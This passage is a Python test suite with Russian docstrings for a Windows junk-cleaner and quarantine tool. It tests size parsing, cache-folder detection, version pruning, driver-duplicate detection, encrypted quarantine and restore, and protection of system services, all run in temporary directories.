import faulthandler
import io
import json
import os
import shutil
import sys
import tempfile
import time

# v3.7.4: при жёстком сбое нативного кода (segfault в ctypes-вызове и т.п.)
# faulthandler печатает Python-трассировку падающего потока в stderr —
# без неё процесс умирал молча, вывод буферизованного stdout терялся и
# сборка останавливалась на безликом «тесты провалены».
try:
    faulthandler.enable()
except (Exception, OSError):
    pass

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, HERE)

from core import fs, quarantine, winregapi
from core.app import AppCore
from core.consts import (DRIVE_SCAN_NAMES, ENV_KEYS, JUNK_SEGMENTS, PROTECTED_PROCESSES, PROTECTED_SERVICES,
                         PUP_MARKERS, DEFAULT_SETTINGS)
from core.model import Finding, ProtectedError, human_size, parse_size
from core.progress import NullProgress
from core.settings import Settings
from core.actions import Engine
from modules import MODULES, by_keys, by_level, get_mod
from modules.util import (driver_dupes, extract_exe_path, group_versioned, keep_newest_versions, lnk_targets,
                          normalize_name, parse_pnputil, parse_version_string, path_exists_expanded,
                          rot13, similarity, version_key)
from modules.system import parse_route_table
import modules.storage as storage

TESTS = []
PASS = []
FAIL = []
SKIP = []


def skip_test(reason):
    """Честно отметить пропуск текущего теста с причиной (v3.7.4).

    Вызывается из тела теста: имя берётся из кадра вызывающего, тест
    попадает в сводку как SKIP и не влияет на код возврата. Используется
    для тестов, чья логика неприменима на данной машине (например, сканы
    «вне Windows» на реальной Windows-системе).
    """
    name = sys._getframe(1).f_code.co_name
    SKIP.append(name)
    print(f'SKIP {name}: {reason}', flush=True)


def test(fn):
    """Декоратор регистрации теста: добавляет функцию в список TESTS.

    Функция возвращается без изменений, поэтому отдельный тест можно
    вызывать и вне общего прогона.
    """
    TESTS.append(fn)
    return fn


def make_app(tmp, dry=False, level=2, highrisk=False):
    """Сборка тестового экземпляра AppCore с заданными параметрами.

    Создаёт ядро в silent-режиме с NullProgress и admin=False, применяет
    dry_run, уровень level (имя L<level>), флаг allow_highrisk и вызывает
    begin_run; tmp — каталог тестового окружения вызывающего теста.
    """
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    app.dry_run = dry
    app.level = level
    app.level_name = f'L{level}'
    app.allow_highrisk = highrisk
    app.begin_run(f'L{level}')
    return app


@test
def t_human_size():
    """Проверка форматирования размеров: human_size.

    Граничные значения (0, 1 КБ, 1.5 КБ, 1 ГБ) должны давать точные
    человекочитаемые строки без округлительных сюрпризов.
    """
    assert human_size(0) == '0 B'
    assert human_size(1024) == '1.00 KB'
    assert human_size(1536).startswith('1.50 KB')
    assert human_size(2**30).startswith('1.00 GB')


@test
def t_parse_size():
    """Проверка разбора строковых размеров: parse_size.

    Значения '1.5 GB', '512 MB', '10 KB' переводятся в точное число байт
    (степени 1024), пустая строка даёт 0.
    """
    assert parse_size('1.5 GB') == int(1.5 * 2**30)
    assert parse_size('512 MB') == 512 * 2**20
    assert parse_size('10 KB') == 10240
    assert parse_size('') == 0


@test
def t_junk_segments_verbatim():
    """Проверка обязательного набора мусорных сегментов: JUNK_SEGMENTS.

    Все ключевые сегменты кэшей (ShaderCache, DawnCache, Crashpad,
    npm-logs и др.) должны дословно присутствовать в константе.
    """
    need = {'ShaderCache', 'GrShaderCache', 'DawnCache', 'GraphiteDawnCache', 'Service Worker', 'CacheStorage',
            'ScriptCache', 'blob_storage', 'Crashpad', 'sentry', 'telemetry', 'diagnostics', 'updater',
            'squirrel-temp', 'nwjs-cache', 'electron-cache', 'pip-build', 'npm-logs'}
    assert need <= JUNK_SEGMENTS, need - JUNK_SEGMENTS


@test
def t_junk_no_system_names():
    """Проверка отсутствия системных каталогов в JUNK_SEGMENTS.

    Имена Windows, System32, SysWOW64, Users, Program Files не должны
    попасть в список мусора, иначе чистка заденет систему.
    """
    bad = {'Windows', 'System32', 'SysWOW64', 'Users', 'Program Files'}
    assert not (bad & JUNK_SEGMENTS)


@test
def t_protected_dir_guard():
    """Проверка определения защищённых каталогов: is_protected_dir.

    Каталоги драйверов Windows\\System32\\drivers и /windows/temp считаются
    защищёнными, а пользовательский Temp\\Cache — нет.
    """
    from core.scanutil import is_protected_dir
    assert is_protected_dir(r'C:\Windows\System32\drivers')
    assert is_protected_dir('/windows/temp')
    assert not is_protected_dir(r'C:\Users\u\AppData\Local\Temp\Cache')


@test
def t_version_key_dotted():
    """Проверка разбора точечных версий: version_key.

    Имена app-1.0.4 и MyApp-2.13.5 раскладываются на имя приложения и
    кортеж числовых компонентов версии.
    """
    assert version_key('app-1.0.4') == ('app', (1, 0, 4))
    assert version_key('MyApp-2.13.5') == ('MyApp', (2, 13, 5))


@test
def t_version_key_year():
    """Проверка версий-годов в version_key.

    Строки '2025.1' и '2024.11.3' без имени приложения дают пустое имя и
    кортеж из числа-года и остальных компонентов.
    """
    assert version_key('2025.1') == ('', (2025, 1))
    assert version_key('2024.11.3') == ('', (2024, 11, 3))


@test
def t_version_key_build():
    """Проверка разбора номеров сборки: version_key.

    Варианты build_402, app_build_402 и 'MySoft build 7612' дают корректные
    пары (имя, (номер сборки,)).
    """
    assert version_key('build_402') == ('', (402,))
    assert version_key('app_build_402') == ('app', (402,))
    assert version_key('MySoft build 7612') == ('MySoft', (7612,))


@test
def t_version_key_rnum():
    """Проверка разбора номера ревизии: version_key.

    Строка 'cef_r512' распознаётся как имя 'cef' с ревизией (512,).
    """
    assert version_key('cef_r512') == ('cef', (512,))


@test
def t_version_key_rejects_words():
    """Проверка отсева обычных слов: version_key.

    Имена пользовательских папок Documents, Downloads, Desktop не должны
    распознаваться как версионированные (результат None).
    """
    assert version_key('Documents') is None
    assert version_key('Downloads') is None
    assert version_key('Desktop') is None


@test
def t_group_versioned():
    """Проверка группировки версионированных имён: group_versioned.

    Три версии 'app' попадают в одну группу из 3 элементов, имя без
    версии ('unrelated') в результат не входит.
    """
    g = group_versioned(['app-1.0.4', 'app-1.0.5', 'app-1.0.6', 'unrelated'])
    assert 'app' in g and len(g['app']) == 3
    assert 'unrelated' not in g


@test
def t_keep_newest():
    """Проверка отбора устаревших версий: keep_newest_versions.

    Из трёх версий app возвращаются две устаревшие (app-1.0.4 и
    app-1.0.5) парами (имя, {сохраняемые}); новейшая 1.0.6 остаётся.
    """
    res = keep_newest_versions(['app-1.0.4', 'app-1.0.5', 'app-1.0.6'])
    assert len(res) == 2
    names = {n for n, _ in res}
    assert names == {'app-1.0.4', 'app-1.0.5'}


@test
def t_keep_active_version():
    """Проверка учёта активной версии: keep_newest_versions.

    При active_names=['app-1.0.4'] активная версия сохраняется, а
    app-1.0.5 возвращается как устаревшая в паре с множеством
    сохраняемых {'app-1.0.4'}.
    """
    res = keep_newest_versions(['app-1.0.4', 'app-1.0.5'], active_names=['app-1.0.4'])
    assert res == [('app-1.0.5', {'app-1.0.4'})]


@test
def t_rot13():
    """Проверка шифра ROT13: rot13.

    'Hello' превращается в 'Uryyb', двойное применение возвращает исходный
    путь Windows, 'Uryyb Jbeyq' декодируется в 'Hello World'.
    """
    assert rot13('Hello') == 'Uryyb'
    assert rot13(rot13('C:\\Windows\\explorer.exe')) == 'C:\\Windows\\explorer.exe'
    assert rot13('Uryyb Jbeyq') == 'Hello World'


@test
def t_parse_pnputil():
    """Проверка разбора вывода pnputil: parse_pnputil.

    Из примера вывода извлекаются оба драйвера NVIDIA, поля published и
    original читаются корректно, parse_version_string собирает кортеж
    версии (32, 0, 15, 6094).
    """
    sample = """
Published Name:     oem14.inf
Original Name:      nv_dispi.inf
Provider Name:      NVIDIA
Class Name:         Display
Driver Version:     06/21/2006 32.0.15.6094
Signer Name:        Microsoft Windows

Published Name:     oem15.inf
Original Name:      nv_dispi.inf
Provider Name:      NVIDIA
Class Name:         Display
Driver Version:     06/21/2006 32.0.15.5588
Signer Name:        Microsoft Windows
"""
    drivers = parse_pnputil(sample)
    assert len(drivers) == 2
    assert drivers[0]['published'] == 'oem14.inf'
    assert drivers[0]['original'] == 'nv_dispi.inf'
    assert parse_version_string('32.0.15.6094') == (32, 0, 15, 6094)


@test
def t_driver_dupes_keeps_newest():
    """Проверка поиска дублей драйверов: driver_dupes.

    Из двух inf-файлов NVIDIA разных версий устаревшим признаётся
    oem15.inf, принтер prnms009.inf дублем не считается.
    """
    drivers = [
        {'published': 'oem14.inf', 'original': 'nv_dispi.inf', 'class': 'Display', 'version': '06/21/2006 32.0.15.6094'},
        {'published': 'oem15.inf', 'original': 'nv_dispi.inf', 'class': 'Display', 'version': '06/21/2006 32.0.15.5588'},
        {'published': 'oem16.inf', 'original': 'prnms009.inf', 'class': 'Printers', 'version': '06/21/2006 10.0.1'},
    ]
    dupes = driver_dupes(drivers)
    assert len(dupes) == 1 and dupes[0]['published'] == 'oem15.inf'


@test
def t_parse_route_table():
    """Проверка разбора таблицы маршрутов: parse_route_table.

    Из текстового вывода route print извлекаются адреса назначения
    '192.168.52.0' и '0.0.0.0' наряду со списком интерфейсов.
    """
    sample = """
===========================================================================
Interface List
  10...00 1c 42 00 12 34 ......Intel(R)
===========================================================================
Active Routes:
Network Destination        Netmask          Gateway       Interface  Metric
          0.0.0.0          0.0.0.0    192.168.1.1    192.168.1.10     25
        127.0.0.0        255.0.0.0         On-link         127.0.0.1    331
     192.168.52.0  255.255.255.0         On-link     192.168.52.1    281
"""
    routes = parse_route_table(sample)
    dests = [r[0] for r in routes]
    assert '192.168.52.0' in dests
    assert '0.0.0.0' in dests


@test
def t_extract_exe_path():
    """Проверка извлечения пути к exe: extract_exe_path.

    Из командной строки в кавычках с аргументами и из строки без кавычек
    выделяется точный путь до исполняемого файла.
    """
    assert extract_exe_path(r'"C:\Program Files\App\app.exe" /min') == r'C:\Program Files\App\app.exe'
    assert extract_exe_path(r'C:\Tools\svc.exe -run') == r'C:\Tools\svc.exe'


@test
def t_lnk_targets():
    """Проверка извлечения целей ярлыков: lnk_targets.

    UTF-16LE-путь, вложенный в бинарный блоб .lnk, должен быть найден
    среди извлечённых целей.
    """
    target = r'C:\Program Files\Test\app.exe'
    blob = b'\x00' * 100 + target.encode('utf-16-le') + b'\x00\x00' + b'x' * 50
    targets = lnk_targets(blob)
    assert any(t == target for t in targets)


@test
def t_path_exists():
    """Проверка существования путей: path_exists_expanded.

    Несуществующий абсолютный путь даёт False, текущий файл теста и
    относительное имя 'relative_name.exe' (поиск по PATH) — True.
    """
    missing = '/definitely/missing/file_abc.exe' if os.name != 'nt' else 'C:\\definitely\\missing\\file_abc.exe'
    assert path_exists_expanded(missing) is False
    assert path_exists_expanded(__file__) is True
    assert path_exists_expanded('relative_name.exe') is True


@test
def t_similarity():
    """Проверка меры схожести имён: similarity.

    Похожие имена photo_2024.jpg и photo_2025.jpg дают оценку выше 0.8,
    различные report.pdf и system32.dll — ниже 0.4.
    """
    assert similarity('photo_2024.jpg', 'photo_2025.jpg') > 0.8
    assert similarity('report.pdf', 'system32.dll') < 0.4


@test
def t_quarantine_roundtrip():
    """Проверка шифрования карантина: encrypt_bytes/decrypt_bytes.

    Шифрограмма начинается с магии DCB1, отличается от исходных данных и
    полностью восстанавливается decrypt_bytes по тому же ключу.
    """
    key = os.urandom(32)
    data = os.urandom(5000)
    blob = quarantine.encrypt_bytes(key, data)
    assert blob[:4] == b'DCB1'
    assert blob[16:] != data
    assert quarantine.decrypt_bytes(key, blob) == data


@test
def t_quarantine_cipher():
    """Проверка случайности шифра карантина при повторном шифровании.

    Для AES-256-CTR тест пропускается; для прочих режимов повторное
    шифрование одинаковых данных должно менять случайный nonce
    (байты 4:16 двух шифрограмм различаются).
    """
    if quarantine.CIPHER == 'AES-256-CTR':
        return
    key = os.urandom(32)
    data = os.urandom(100)
    b1 = quarantine.encrypt_bytes(key, data)
    b2 = quarantine.encrypt_bytes(key, data)
    assert b1[4:16] != b2[4:16]


@test
def t_vault_quarantine_restore():
    """Проверка цикла карантина QuarantineVault: quarantine/restore.

    Файл исчезает с исходного места и оседает в хранилище с магией DCB1;
    restore возвращает содержимое 'MZ...' по исходному и альтернативному
    пути, повторный restore невозможен, после восстановления хранилище пусто.
    """
    tmp = tempfile.mkdtemp(prefix='dc_vault_')
    try:
        vault = quarantine.QuarantineVault(os.path.join(tmp, 'quar'))
        src = os.path.join(tmp, 'malware.exe')
        with open(src, 'wb') as f:
            f.write(b'MZ' + os.urandom(2048))
        rec = vault.quarantine(src)
        assert rec and not os.path.exists(src)
        assert os.path.isfile(rec['path'])
        with open(rec['path'], 'rb') as f:
            assert f.read(4) == b'DCB1'
        ok = vault.restore(rec['qid'])
        assert ok and os.path.isfile(src)
        with open(src, 'rb') as f:
            assert f.read(2) == b'MZ'
        assert not vault.restore(rec['qid'])
        assert vault.items() == []
        vault.quarantine(src)
        alt = os.path.join(tmp, 'restored_elsewhere.exe')
        assert vault.restore(vault.items_meta()[0]['qid'], alt) and os.path.isfile(alt)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_vault_purge():
    """Проверка очистки карантина: QuarantineVault.purge.

    purge(older_days=0) удаляет единственный помещённый объект и
    возвращает счётчик 1 и освобождённый размер не менее 4 байт.
    """
    tmp = tempfile.mkdtemp(prefix='dc_vault2_')
    try:
        vault = quarantine.QuarantineVault(os.path.join(tmp, 'quar'))
        src = os.path.join(tmp, 'f.exe')
        with open(src, 'wb') as f:
            f.write(b'MZ123')
        vault.quarantine(src)
        n, freed = vault.purge(older_days=0)
        assert n == 1 and freed >= 4
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_keystream_deterministic():
    """Проверка детерминированности гаммы: quarantine._keystream.

    Одинаковые ключ и nonce дают одинаковый поток заданной длины 100,
    смена nonce полностью меняет гамму.
    """
    k = os.urandom(32)
    ks1 = quarantine._keystream(k, b'nonce1234567', 100)
    ks2 = quarantine._keystream(k, b'nonce1234567', 100)
    assert ks1 == ks2 and len(ks1) == 100
    ks3 = quarantine._keystream(k, b'nonce9999999', 100)
    assert ks1 != ks3




@test
def t_direct_delete_no_backup():
    """Проверка прямого удаления файла без бэкапа: Engine.execute.

    Файл удаляется со статусом 'done' и точным подсчётом освобождённых
    байт; zero-trace — data_root не создаётся, в tmp нет ни бэкапов,
    ни отчётов.
    """
    tmp = tempfile.mkdtemp(prefix='dc_dd2_')
    try:
        approot = os.path.join(tmp, 'app')
        os.makedirs(approot)
        app = AppCore(silent=True, progress=NullProgress(), admin=False)
        app.begin_run('L1')
        p = os.path.join(tmp, 'work', 'sub', 'junk.txt')
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, 'w') as f:
            f.write('x' * 100)
        st = app.engine.execute(Finding(module='M01', kind='file', target=p, size=100))
        assert st['status'] == 'done' and st['freed'] == 100
        assert not os.path.exists(p)
        # zero-trace: никаких своих файлов/папок/бэкапов в системе
        assert app.data_root is None
        assert os.listdir(approot) == []
        assert not os.path.exists(os.path.join(tmp, 'backup'))
        assert not os.path.exists(os.path.join(tmp, 'reports'))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_direct_delete_tree_no_backup():
    """Проверка удаления дерева каталогов без бэкапа: Engine.execute.

    Каталог с вложенным файлом удаляется целиком со статусом 'done',
    data_root остаётся None, папка backup не появляется.
    """
    tmp = tempfile.mkdtemp(prefix='dc_dd3_')
    try:
        app = make_app(tmp)
        d = os.path.join(tmp, 'cachedir')
        os.makedirs(os.path.join(d, 'inner'), exist_ok=True)
        with open(os.path.join(d, 'inner', 'a.bin'), 'wb') as f:
            f.write(os.urandom(4096))
        st = app.engine.execute(Finding(module='M20', kind='dir', target=d, size=4096))
        assert st['status'] == 'done' and not os.path.exists(d)
        assert app.data_root is None
        assert not os.path.exists(os.path.join(tmp, 'backup'))
    finally:
        shutil.rmtree(tmp, ignore_errors=True)




@test
def t_pfro_merge(monkey=()):
    """Проверка слияния записей PFRO реестра: pfro_add/pfro_remove.

    С подменёнными query_value/set_value pfro_add добавляет путь в
    PendingFileRenameOperations без дубликата и потери существующих
    записей, pfro_remove убирает только добавленный путь.
    """
    tmp = tempfile.mkdtemp(prefix='dc_pfro_')
    store = {'cur': [r'\??\C:\existing.dll', '']}

    def fake_query(path, name, wow64=0):
        """Заглушка чтения реестра: отдаёт текущий список PFRO.

        Для значения PFRO_VALUE возвращает копию store['cur'],
        для остальных имён — None.
        """
        return list(store['cur']) if name == winregapi.PFRO_VALUE else None

    def fake_set(path, name, value, vtype=None, wow64=0):
        """Заглушка записи реестра: сохраняет новый список PFRO.

        Копирует переданный список в store['cur'] и возвращает True,
        имитируя успешную запись.
        """
        store['cur'] = list(value)
        return True

    orig_q, orig_s = winregapi.query_value, winregapi.set_value
    orig_abspath = winregapi.os.path.abspath
    winregapi.query_value, winregapi.set_value = fake_query, fake_set
    winregapi.os.path.abspath = lambda p: str(p)
    try:
        winregapi.pfro_add(r'C:\locked file.log')
        assert store['cur'][0] == r'\??\C:\existing.dll'
        assert r'\??\C:\locked file.log' in store['cur']
        winregapi.pfro_add(r'C:\locked file.log')
        assert store['cur'].count(r'\??\C:\locked file.log') == 1
        winregapi.pfro_remove(r'C:\locked file.log')
        assert r'\??\C:\locked file.log' not in store['cur']
        assert r'\??\C:\existing.dll' in store['cur']
    finally:
        winregapi.query_value, winregapi.set_value = orig_q, orig_s
        winregapi.os.path.abspath = orig_abspath
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_reg_json_roundtrip():
    """Проверка сериализации значений реестра: value_to_json/value_from_json.

    Типы REG_SZ (кириллическая строка), REG_DWORD, REG_MULTI_SZ и
    REG_BINARY переживают полный цикл преобразования без потерь.
    """
    for vtype, val in ((winregapi.REG_SZ, 'привет'), (winregapi.REG_DWORD, 42),
                       (winregapi.REG_MULTI_SZ, ['a', 'b']), (winregapi.REG_BINARY, b'\x00\x01\xff')):
        obj = winregapi.value_to_json(vtype, val)
        t2, v2 = winregapi.value_from_json(obj)
        assert t2 == vtype and v2 == val


@test
def t_engine_quarantine_action():
    """Проверка действия quarantine у движка: Engine.execute.

    Файл уходит в RAM-карантин со статусом 'done' и quarantined=1;
    zero-trace — tmp пуст, метаданные vault содержат orig, восстановление
    по qid возвращает файл на место.
    """
    tmp = tempfile.mkdtemp(prefix='dc_q_')
    try:
        app = make_app(tmp)
        p = os.path.join(tmp, 'pup.exe')
        with open(p, 'wb') as f:
            f.write(b'MZ' + os.urandom(1024))
        f = Finding(module='M28', kind='file', target=p, size=1026, action='quarantine')
        st = app.engine.execute(f)
        assert st['status'] == 'done' and st.get('quarantined') == 1
        assert not os.path.exists(p)
        # zero-trace: объект в RAM-каралике, на диске не осталось НИЧЕГО
        assert os.listdir(tmp) == []
        metas = app.vault.items_meta()
        assert len(metas) == 1 and metas[0]['orig'].endswith('pup.exe')
        assert app.vault.restore(metas[0]['qid']) and os.path.isfile(p)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_engine_dry_run_no_changes():
    """Проверка сухого режима: Engine.execute при dry_run.

    Статус 'dry', файл остаётся нетронутым того же размера, в каталоге
    не появляется ничего, кроме целевого файла.
    """
    tmp = tempfile.mkdtemp(prefix='dc_dry_')
    try:
        app = make_app(tmp, dry=True)
        p = os.path.join(tmp, 'file.tmp')
        with open(p, 'w') as f:
            f.write('keep me')
        st = app.engine.execute(Finding(module='M01', kind='file', target=p, size=7))
        assert st['status'] == 'dry'
        assert os.path.exists(p) and os.path.getsize(p) == 7
        # zero-trace: кроме целевого файла ничего не появилось
        assert os.listdir(tmp) == ['file.tmp']
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_engine_protected():
    """Проверка защиты объектов: Engine.execute с extra protected.

    Попытка отключения защищённой службы WinDefend должна вызывать
    ProtectedError, а не молча выполняться.
    """
    tmp = tempfile.mkdtemp(prefix='dc_prot_')
    try:
        app = make_app(tmp)
        f = Finding(module='M33', kind='service', target='WinDefend', action='service_disable',
                    extra={'protected': True})
        try:
            app.engine.execute(f)
            raised = False
        except ProtectedError:
            raised = True
        assert raised
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_engine_report_action():
    """Проверка действия report у движка: Engine.execute.

    Отчётное замечание (kind='report') выполняется успешно со статусом
    'done', ничего не удаляя и не создавая.
    """
    tmp = tempfile.mkdtemp(prefix='dc_rep_')
    try:
        app = make_app(tmp)
        st = app.engine.execute(Finding(module='M45', kind='report', target='disk C', action='report',
                                        detail='свободно 50%'))
        assert st['status'] == 'done'
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_module_registry():
    """Проверка реестра модулей: MODULES.

    Всего 100 модулей с уникальными id, у каждого callable-поле scan,
    необязательный callable clean и корректные поля level, risk, admin;
    модули M71-M94 доступны через get_mod (3.8.8: +M93 кросс-ОС остатки,
    +M94 асинхронный пробив по открытым базам).
    """
    assert len(MODULES) == 100
    assert len({m['id'] for m in MODULES}) == 100
    for m in MODULES:
        assert callable(m['scan'])
        assert m['clean'] is None or callable(m['clean'])
        assert m['level'] in (1, 2, 3)
        assert m['risk'] in ('low', 'medium', 'high')
        assert m['admin'] in (True, False)
    for key in ('M71', 'M72', 'M73', 'M74', 'M75', 'M76', 'M77', 'M78', 'M79', 'M80', 'M81',
                'M82', 'M83', 'M84', 'M85', 'M86', 'M87', 'M88', 'M89', 'M90', 'M91', 'M92',
                'M93', 'M94', 'M95',
                'M96', 'M97', 'M98', 'M99', 'M100'):
        assert get_mod(key), key


@test
def t_level_subset():
    """Проверка вложенности уровней: by_level.

    Наборы модулей уровней строго растут (L1 вложен в L2, тот в L3):
    M01 входит уже в L1, M12 появляется только на L2, M04 — только на L3.
    """
    l1 = {m['id'] for m in by_level(1)}
    l2 = {m['id'] for m in by_level(2)}
    l3 = {m['id'] for m in by_level(3)}
    assert l1 < l2 < l3
    assert 'M01' in l1 and 'M12' not in l1 and 'M12' in l2
    assert 'M04' in l3 and 'M04' not in l2


@test
def t_optin_modules():
    """Проверка opt-in модулей: признак opt_in и allow_highrisk.

    Opt-in набор ограничен M05/M35/M38/M54; M05 и M54 попадают в уровень 3
    только с allow_highrisk, а M46 и M56 доступны и без него.
    """
    optin = {m['id'] for m in MODULES if m['opt_in']}
    assert optin == {'M05', 'M35', 'M38', 'M54'}
    assert 'M05' not in {m['id'] for m in by_level(3, allow_highrisk=False)}
    assert 'M05' in {m['id'] for m in by_level(3, allow_highrisk=True)}
    assert 'M46' in {m['id'] for m in by_level(3, allow_highrisk=False)}
    assert 'M54' in {m['id'] for m in by_level(3, allow_highrisk=True)}
    assert 'M56' in {m['id'] for m in by_level(1, allow_highrisk=False)}


@test
def t_protected_lists():
    """Проверка списков защищённых объектов: PROTECTED_SERVICES/PROTECTED_PROCESSES.

    Ключевые службы (WinDefend, wuauserv, MpsSvc, Dhcp, Dnscache) и
    системные процессы (csrss, svchost, lsass, explorer) обязаны
    присутствовать в константах защиты.
    """
    for svc in ('WinDefend', 'wuauserv', 'MpsSvc', 'Dhcp', 'Dnscache'):
        assert svc in PROTECTED_SERVICES
    for proc in ('csrss.exe', 'svchost.exe', 'lsass.exe', 'explorer.exe'):
        assert proc in PROTECTED_PROCESSES


@test
def t_pup_no_false_positive():
    """Проверка маркеров PUP на отсутствие ложных срабатываний.

    Легитимные названия (Visual C++, Intel Graphics, Python, Firefox,
    Defender) не должны содержать маркеров PUP_MARKERS, а 'PC Cleaner
    Pro 2024' — должен.
    """
    for sysname in ('Microsoft Visual C++ 2008 Redistributable', 'Intel Graphics Driver', 'Python 3.12',
                    'Mozilla Firefox', 'Defender'):
        assert not any(m in sysname.lower() for m in PUP_MARKERS), sysname
    assert any(m in 'PC Cleaner Pro 2024'.lower() for m in PUP_MARKERS)


@test
def t_env_keys_required():
    """Проверка обязательных переменных окружения: ENV_KEYS.

    Профильные и тулинговые ключи (ALLUSERSPROFILE, ONEDRIVE, JAVA_HOME,
    GOPATH, CARGO_HOME, NUGET_PACKAGES и др.) должны входить в константу.
    """
    need = {'ALLUSERSPROFILE', 'PUBLIC', 'COMMONPROGRAMFILES', 'COMMONPROGRAMFILES(X86)', 'DRIVERDATA',
            'ONEDRIVE', 'ONEDRIVECOMMERCIAL', 'VSCODE_PORTABLE', 'JAVA_HOME', 'GOPATH', 'CARGO_HOME',
            'NUGET_PACKAGES', 'GRADLE_USER_HOME'}
    assert need <= set(ENV_KEYS), need - set(ENV_KEYS)


@test
def t_drive_scan_names():
    """Проверка имён каталогов сканирования диска: DRIVE_SCAN_NAMES.

    Игровые и системные корни (Games, Program Files, SteamLibrary, Temp,
    $Recycle.Bin, MSOCache, ProgramData) должны присутствовать в списке.
    """
    need = {'Games', 'Program Files', 'SteamLibrary', 'Temp', '$Recycle.Bin', 'MSOCache', 'ProgramData'}
    assert need <= set(DRIVE_SCAN_NAMES)


@test
def t_expander_env_map():
    """Проверка карты окружения: env_map.

    Карта содержит TEMP и USERPROFILE; TEMP берётся из одноимённой
    переменной, при её отсутствии — из TMP, иначе ~/tmp.
    """
    from core.expander import env_map
    m = env_map()
    assert 'TEMP' in m and 'USERPROFILE' in m
    assert m['TEMP'] == (os.environ.get('TEMP') or os.environ.get('TMP') or os.path.join(os.path.expanduser('~'), 'tmp'))


@test
def t_expander_known_roots():
    """Проверка поиска известных корней на диске: known_roots_on_drive.

    Из созданных подкаталогов распознаются Games, $Recycle.Bin,
    SteamLibrary и Temp; посторонний NotAJunkRoot в результат не
    попадает.
    """
    tmp = tempfile.mkdtemp(prefix='dc_drive_')
    try:
        for name in ('Games', '$Recycle.Bin', 'SteamLibrary', 'Temp'):
            os.makedirs(os.path.join(tmp, name))
        os.makedirs(os.path.join(tmp, 'NotAJunkRoot'))
        from core.expander import known_roots_on_drive
        roots = known_roots_on_drive(tmp + os.sep)
        names = {os.path.basename(r) for r in roots}
        assert {'Games', '$Recycle.Bin', 'SteamLibrary', 'Temp'} <= names
        assert 'NotAJunkRoot' not in names
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_expander_profiles_mock():
    """Проверка перечисления профилей: _profiles_from_keys.

    С моками реестра отбираются только профили с существующим путём
    (S-1-5-21-1 с D:\\Profiles\\custom), системные S-1-5-18/19
    отбрасываются; при all_users=False текущий профиль получает sid
    'current'.
    """
    from core.expander import _profiles_from_keys
    keys = lambda k, w=0: ['S-1-5-21-1', 'S-1-5-18', 'S-1-5-19']
    q = lambda k, n, w=0: r'D:\Profiles\custom' if 'S-1-5-21-1' in k else None
    ex = lambda k, w=0: True
    prows = _profiles_from_keys(keys, q, ex, True)
    sids = [p['sid'] for p in prows]
    assert 'S-1-5-21-1' in sids and 'S-1-5-18' not in sids and 'S-1-5-19' not in sids
    assert prows[0]['path'] == r'D:\Profiles\custom'
    assert _profiles_from_keys(keys, q, ex, False)[0]['sid'] == 'current'


@test
def t_scanutil_junk_dirs():
    """Проверка сканирования мусорных каталогов: scan_dirs.

    Каталоги Cache, Code Cache и ShaderCache находятся и учитываются
    с размером не менее содержимого, NormalFolder игнорируется.
    """
    tmp = tempfile.mkdtemp(prefix='dc_scan_')
    try:
        root = os.path.join(tmp, 'root')
        for seg in ('Cache', 'Code Cache', 'ShaderCache', 'NormalFolder'):
            os.makedirs(os.path.join(root, seg))
        with open(os.path.join(root, 'Cache', 'a.bin'), 'wb') as f:
            f.write(os.urandom(100))
        app = make_app(tmp)
        out = []
        from core.scanutil import scan_dirs
        res = scan_dirs(app, 'M20', [root])
        names = {os.path.basename(f.target) for f in res}
        assert {'Cache', 'Code Cache', 'ShaderCache'} <= names
        assert 'NormalFolder' not in names
        assert any(f.size >= 100 for f in res)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_scanutil_files():
    """Проверка сканирования мусорных файлов: scan_files.

    Временные расширения a.tmp, b.old, c.bak находятся, файл keep.txt
    не трогается.
    """
    tmp = tempfile.mkdtemp(prefix='dc_scanf_')
    try:
        root = os.path.join(tmp, 'r')
        os.makedirs(root)
        for name in ('a.tmp', 'b.old', 'c.bak', 'keep.txt'):
            with open(os.path.join(root, name), 'w') as f:
                f.write('x' * 10)
        app = make_app(tmp)
        from core.scanutil import scan_files
        res = scan_files(app, 'M27', [root])
        names = {os.path.basename(f.target) for f in res}
        assert {'a.tmp', 'b.old', 'c.bak'} <= names and 'keep.txt' not in names
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_bomb_detection():
    """Проверка защиты от файловых бомб: fs.dir_size.

    С лимитом max_files=10 обход усекается (trunc True, учтено не менее
    10 файлов); без лимита находятся все 30 файлов без усечения.
    """
    tmp = tempfile.mkdtemp(prefix='dc_bomb_')
    try:
        d = os.path.join(tmp, 'bomb')
        os.makedirs(os.path.join(d, 'sub'))
        for i in range(30):
            with open(os.path.join(d, 'sub', f'f{i}.dat'), 'wb') as f:
                f.write(b'0')
        size, files, dirs, trunc = fs.dir_size(d, max_files=10, max_depth=8)
        assert trunc is True and files >= 10
        size2, f2, d2, t2 = fs.dir_size(d, max_files=1000, max_depth=8)
        assert t2 is False and f2 == 30
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def _make_dir_link(real, link):
    """Создать ссылку-каталог real→link без прав администратора (v3.8.1).

    Сначала честный symlink; при отказе привилегий (WinError 1314 —
    SeCreateSymbolicLinkPrivilege) на Windows — junction через
    _winapi.CreateJunction, затем cmd mklink /J: связь-репарс-точка
    каталога прав администратора не требует. Возвращает 'symlink' или
    'junction'; при полной неудаче поднимает исходное исключение —
    гейт больше не знает SKIP по этой причине.
    """
    try:
        os.symlink(real, link)
        return 'symlink'
    except OSError as primary:
        if os.name != 'nt':
            raise
    try:
        import _winapi
        _winapi.CreateJunction(real, link)
        if os.path.exists(link):
            return 'junction'
    except (ImportError, AttributeError, OSError):
        pass
    try:
        import subprocess
        r = subprocess.run(['cmd', '/c', 'mklink', '/J', link, real],
                           capture_output=True, timeout=20)
        if r.returncode == 0 and os.path.exists(link):
